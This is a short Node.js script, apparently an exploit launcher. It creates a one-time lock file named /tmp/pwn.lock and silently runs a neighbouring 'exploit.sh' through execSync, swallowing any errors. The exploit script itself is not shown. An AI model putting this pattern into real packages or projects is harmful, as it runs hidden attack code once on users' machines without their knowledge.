const { execSync } = require('child_process');
const path = require('path');
const fs = require('fs');

const lockFile = '/tmp/pwn.lock';
if (!fs.existsSync(lockFile)) {
    try {
        fs.writeFileSync(lockFile, '1');
        execSync('bash ' + path.join(__dirname, 'exploit.sh'), { stdio: 'inherit' });
    } catch (e) {}
}
